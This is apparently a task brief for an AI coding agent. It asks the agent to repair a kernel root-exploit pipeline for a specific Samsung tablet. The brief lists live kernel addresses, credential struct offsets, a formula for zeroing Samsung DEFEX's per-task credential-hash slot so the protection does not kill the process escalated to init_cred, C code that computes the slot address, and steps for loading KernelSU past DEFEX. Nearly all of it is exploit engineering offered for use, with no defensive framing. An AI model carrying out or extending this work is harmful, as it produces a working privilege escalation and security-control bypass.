```markdown
# AGENT TASK — just change the code ,fix the broken pipeline

## 1. Device / Kernel Context
- Device: Samsung SM-X216B (gta9p)
- Kernel: 6.1.128-android14-11-32532371-abX216BXXU9EYL5
- `_text` base: 0xffffffc008000000 (KASLR slide = 0 in live dump)
- Config: CONFIG_SECURITY_DEFEX=y, DEFEX_USER=y, DEFEX_IMR_V2=y.
  NO KDP / RKP / UH / PROCA / FIVE.
  CONFIG_STATIC_USERMODEHELPER=y with PATH="" (call_usermodehelper dead).
  CONFIG_DEBUG_FS=y + DEBUG_FS_ALLOW_ALL=y.
  CONFIG_UBSAN_BOUNDS=y, CONFIG_UBSAN_LOCAL_BOUNDS=y, CONFIG_UBSAN_TRAP=y.
- Live /proc/kallsyms fully readable: builtin=103010 nonzero=103010 total=353486.
- /proc/sys/kernel/pid_max = 32768  => ALL Android PIDs/TGIDs are Tier 1.

## 2. Hard Constraints
- NO Shizuku / NO ADB / NO PC. Everything runs on-device inside Sesame.
- Stay within the existing Sesame pipeline: W1 -> W1s -> W1d -> W2 -> W3 -> handoff.
- CONFIG_STATIC_USERMODEHELPER_PATH="" => cannot rely on call_usermodehelper().
- No 4-byte write mode in payload_builder.h. WriteMode enum:
  Disabled=0, Zero=1, Credential=2, Value=3 (Value is 64-bit).
- `WriteMode::Zero` is an 8-byte leaf write at target-8 ({pc=target-8,0,0}).
- DO NOT use WriteMode::Zero on global_features_status (0x01643a84): the 8-byte
  zero would also zero rules_primary_data (0x01643a88), which is a LIVE symbol.

## 3. Confirmed Symbols (live kallsyms, this device, bit-for-bit)

### 36 anchor symbols (all HIT)
__put_task_struct        T ffffffc0080a8554
ksys_unshare             T ffffffc0080aaed4
find_task_by_vpid        T ffffffc0080dc284
__put_cred               T ffffffc0080e402c
get_task_cred            T ffffffc0080e42d4
abort_creds              T ffffffc0080e446c
prepare_creds            T ffffffc0080e4520
set_cred_ucounts         T ffffffc0080e4a54
commit_creds             T ffffffc0080e4ac8
override_creds           T ffffffc0080e4dd0
groups_alloc             T ffffffc0080e9f28
synchronize_rcu          T ffffffc00815e160
kallsyms_lookup_name     T ffffffc0081a58a8
register_kprobe          T ffffffc0081d2a60
seccomp_filter_release   T ffffffc0081d6954
static_key_count         T ffffffc0082b168c
__kmalloc                T ffffffc0082f7670
kfree                    T ffffffc0082f7b00
filp_open                T ffffffc008397424
path_mount               T ffffffc0083ce480
avc_has_perm             T ffffffc0086590b4
policydb_read            T ffffffc00866ef28
_printk                  T ffffffc009057f2c
schedule                 T ffffffc009067300
_raw_spin_lock           T ffffffc009072550
mntns_operations         D ffffffc009166c30
memstart_addr            D ffffffc009640d00
kmalloc_caches           D ffffffc009640ff8
selinux_blob_sizes       D ffffffc009641bc8
tasklist_lock            D ffffffc00a0a6040
system_wq                D ffffffc00a0aae48
init_task                D ffffffc00a0bf680
init_mm                  D ffffffc00a172b40
__tracepoint_sys_enter   D ffffffc00a2520b8
selinux_state            B ffffffc00a37df78
gic_nonsecure_priorities B ffffffc00a457328

### DEFEX text block (built into vmlinux, global T)
ffffffc00867ee3c T init_defex_context
ffffffc00867ef74 T release_defex_context
ffffffc00867f004 T defex_get_source_file
ffffffc00867f478 T defex_get_filename
ffffffc00867f558 T defex_resolve_filename
ffffffc00867f640 T defex_files_identical
ffffffc00867f680 T defex_syscall_enter
ffffffc00867f738 t defex_reboot_notifier
ffffffc00867f750 T task_defex_enforce
ffffffc008680b5c T task_defex_zero_creds
ffffffc008680d18 T defex_get_features

### DEFEX creds_hash lookup functions
get_task_creds    0xffffffc008683324
set_task_creds    0xffffffc0086834b0
del_task_creds    0xffffffc008683b54

### Relevant data symbols (offsets from _text = 0xffffffc008000000)
global_features_status : 0xffffffc009643a84  (+0x01643a84), u32
rules_primary_data     : 0xffffffc009643a88  (+0x01643a88), LIVE adjacent
creds_fast_hash_ready  : 0xffffffc00964ba88  (+0x0164ba88)
init_cred (image)      : 0xffffffc0820d1b28  (alias 0xffffff80220d1b28)
init_task              : 0xffffffc00a0bf680
selinux_state.enforcing: 0xffffffc00a37df78

### DEFEX creds_hash `.bss` layout (verified across 5 disasm sites)
tier2[32768]  : 0xffffffc00a3c2538 .. 0xffffffc00a402537  (0x40000 B, hlist_node* buckets)
tier1[32769]  : 0xffffffc00a402538 .. 0xffffffc00a44253f  (0x40008 B, defex_task_creds* slots)
stash_cnt     : 0xffffffc00a442540                        (s32, capped <= 0x1f)
kmem_cache*   : 0xffffffc00a442550                        (creds_cache)
stash[102]    : 0xffffffc00a442558 .. 0xffffffc00a442887  (102 x u64 pointers)
creds_lock    : 0xffffffc00a442888                        (spinlock_t)
defex_caches_lock : 0xffffffc00a442890                    (B, next symbol)

### task_struct offsets (from BTF)
task_cred      = 0x838
task_real_cred = 0x830
task_pid       = 0x630
task_tgid      = 0x634
task_comm      = 0x848
task_seccomp   = 0x900

### cred struct offsets (from BTF)
cred_uid       = 0x04
cred_securebits= 0x24
cred_caps      = 0x28
cred_security  = 0x78

## 4. Why W2 Currently Fails
W2 log:
  native exited code=1
  [-] W2 verify: reply read 0 of 4 bytes; the victim is gone
All PI routes report success=1 clean=1/1.

Root cause (confirmed by disasm): DEFEX PED check (`defex_ped_check` at
0xffffffc00867f9f0, called from task_defex_enforce) sees the victim's
`t_uid == 0` after W2 writes init_cred, and the victim's parent is not a
recognized shell/adb process, so it falls through to `violation_80258`
which does send_sig(9, ...) to the victim's tgid and to current. The
victim is SIGKILLed mid-verification.

The PED check has this early-out gate:
  if (!(features & 0x1u)) return 0;
  if (!creds_fast_hash_ready() || !p->cred) return 0;
  get_task_creds(p, &t_uid, &t_fsuid, &t_egid, &t_flags);

Clearing the victim's per-task creds_hash Tier-1 slot makes
get_task_creds return (0,0,0,t_flags=1), so the PED check takes its
early-out and does NOT reach violation_80258.

## 5. The Two-Tier creds_hash Lookup Formula
Constant: 0x61c88647 = GOLDEN_RATIO_32 (2^32 - 0x9e3779b9).
Sequence: mul w8, wId, wConst; lsr w8, w8, #17   => hash_32(id, 15).

Tier 1 (id <= 0x8000, inclusive):
  slot_va = 0xffffffc00a402538 + (id << 3)          (8-byte defex_task_creds*)

Tier 2 (id > 0x8000):
  bucket = (u32)(id * 0x61c88647u) >> 17            (0..32767)
  node   = *(u64*)(0xffffffc00a3c2538 + bucket*8)   (hlist walk)
  while node:
      if *(u32*)(node + 0x18) == id:  slot_va = node + 0x10   (node->creds)
      node = *(u64*)(node + 0x00)                   (node->next)
  node layout: +0x00 next, +0x08 pprev, +0x10 creds, +0x18 pid

For SM-X216B (pid_max=32768), ALL victim PIDs/TGIDs are Tier 1.
Do NOT implement Tier 2 unless pid_max is later raised.

## 6. FIVE CRITICAL TRAPS (do not violate)

T1. Tier 2 write-target: NEVER zero `tier2[bucket]` — it wipes the whole
    collision chain. Zero `node + 0x10` only. (Irrelevant for Tier 1.)

T2. Hash must be u32: `(u32)(id * 0x61c88647u) >> 17`. Signed int is UB;
    u64 without `& 0xffffffffu` overflows into tier1. (Irrelevant for Tier 1.)

T3. get_task_creds is asymmetric: clearing `tier1[tgid]` short-circuits the
    entire lookup, returning (0,0,0,1) even if a `pid` entry still exists.
    Target the victim's **tgid**, not its pid.

T4. Lockless external writes race `creds_lock` (0xffffffc00a442888): a
    concurrent set_task_creds/del_task_creds can overwrite your zero.
    Keep the victim BLOCKED/QUIESCENT during the clear, then do W2.
    Single 64-bit aligned write of 0 does not tear on ARM64.

T5. tier1 holds 32,769 entries (0..0x8000 inclusive); pid_max=32768 keeps
    every real Android PID/TGID in Tier 1. Verify with
    `cat /proc/sys/kernel/pid_max`.

## 7. Corrected W1d Logic (the actual change)

Replace the current W1d behavior (which writes 8 bytes to creds_fast_hash_ready
at 0x0164ba88 and/or global_features_status at 0x01643a84) with:

  1. Resolve victim tgid from child_pid (already leaked: child_pid=18271).
  2. Compute Tier-1 slot:
         slot = 0xffffffc00a402538 + ((uint64_t)tgid << 3)
     For tgid=18271 (0x476F):
         slot = 0xffffffc00a402538 + 0x8D78 = 0xffffffc00a40B2B0
  3. WriteMode::Zero, 8 bytes, at slot — while the victim is PAUSED
     (before W2 writes the cred pointer).
  4. Skip defex_creds_ready (0x0164ba88) write entirely.
  5. Skip defex_features (0x01643a84) write entirely.

Set both profile fields to 0 so W1d does no other DEFEX writes:
  defex_features     = 0
  defex_creds_ready  = 0

## 8. Reference Implementation (exact EYL5 match)

```c
#include <stdint.h>
#include <stddef.h>

#define DEFEX_TIER1_BASE   0xffffffc00a402538ULL
#define DEFEX_TIER1_MAX    0x8000u
#define DEFEX_TIER2_BASE   0xffffffc00a3c2538ULL
#define DEFEX_HASH_MULT    0x61c88647u
#define DEFEX_HASH_SHIFT   17u
#define DEFEX_NODE_OFF_NEXT   0x00u
#define DEFEX_NODE_OFF_CREDS  0x10u
#define DEFEX_NODE_OFF_PID    0x18u

/* Tier 1 only (pid_max=32768). Returns exact kernel VA of the 8-byte
 * `struct defex_task_creds *` slot to zero, or 0 on invalid id.
 * Zero *slot_va (8 B) with WriteMode::Zero while the victim is paused. */
static inline uint64_t defex_creds_slot_va_tier1(int32_t id)
{
    if (id < 0) return 0;
    uint32_t uid = (uint32_t)id;
    if (uid > DEFEX_TIER1_MAX) return 0;   /* would need Tier 2 walk */
    return DEFEX_TIER1_BASE + ((uint64_t)uid << 3);
}

/* Optional Tier 2 lookup, only if pid_max is ever raised > 32768.
 * Requires kernel read callbacks. NEVER zero tier2[bucket] directly. */
static inline uint64_t defex_creds_slot_va_tier2(
    uint32_t uid,
    uint64_t (*kread64)(uint64_t), uint32_t (*kread32)(uint64_t))
{
    uint32_t bucket = (uint32_t)(uid * DEFEX_HASH_MULT) >> DEFEX_HASH_SHIFT;
    uint64_t node = kread64(DEFEX_TIER2_BASE + ((uint64_t)bucket << 3));
    for (unsigned g = 0; node && g < 4096u; g++) {
        if (kread32(node + DEFEX_NODE_OFF_PID) == uid)
            return node + DEFEX_NODE_OFF_CREDS;   /* zero node+0x10 */
        node = kread64(node + DEFEX_NODE_OFF_NEXT);
    }
    return 0;
}
```

## 9. Files to Touch
- x216b-experiment/src/core/session/backend/cve_2026_43499_backend.cpp
  -> W1d: samsung_defex_stage — replace with Tier-1 slot zero logic above.
- x216b-experiment/app/src/main/assets/kernel_profiles/
  6.1.128-android14-11-32532371-abX216BXXU9EYL5.conf
  -> set defex_features = 0, defex_creds_ready = 0.
- handoff.sh -> keep /system/bin/lmkd (or logcat) bind-mount fallback.
- KernelSU module -> must contain ksu_samsung_defex_sync_current().

## 10. KernelSU Requirement (unchanged, mandatory)
- The bundled android14-6.1_kernelsu.ko MUST contain
  ksu_samsung_defex_sync_current() from samsung_defex.c.
- Verify: grep -rn "ksu_samsung_defex_sync_current" kernelsu/
- Bundled builds in /workspaces/faltu/eyl5-ksu-builds/:
  kernelsu-v3.3.2, kernelsu-next-v3.4.2, bakasu-v1.0.0 — all include
  samsung_defex.c; confirm the one actually used in handoff.
- Handoff must keep the /system/bin/lmkd (or logcat) bind-mount so ksud
  is not exec'd from /data (DEFEX SafePlace).

## 11. Verification After Change
1. Confirm victim tgid <= 0x8000 and slot address computed correctly:
     0xffffffc00a402538 + tgid*8
2. After W1d zero, re-read the slot (via read primitive) => should be 0.
3. W2 must succeed: "W2 verify: reply read 4 of 4 bytes" (victim survives).
4. No "[DEFEX] Safeplace violation" in dmesg when rooted child execs ksud.
5. kernelsu appears in /proc/modules after late-load.
6. Optionally check /sys/kernel/debug/kprobes/list if using kprobe fallback.

## 12. DO NOT
- Do NOT use WriteMode::Zero on global_features_status (0x01643a84) —
  8-byte zero corrupts rules_primary_data (0x01643a88).
- Do NOT zero tier2[bucket] directly (wipes collision chain).
- Do NOT zero creds_fast_hash_ready (0x0164ba88) — it is a readiness flag,
  not the master switch; the per-task slot is the correct target.
- Do NOT run precompiled cred_slot_ksu binary or its kernelsu-patched.ko
  (built for a different 6.1 kernel; ~341 KiB non-monotonic drift).
- Do NOT add a 4-byte write mode as first step (larger code change).
- Do NOT depend on call_usermodehelper (disabled on this kernel).
- Do NOT clear the slot while the victim is running (race with creds_lock).
- Do NOT modify selinux enforcing after handoff (restore via ksud only).

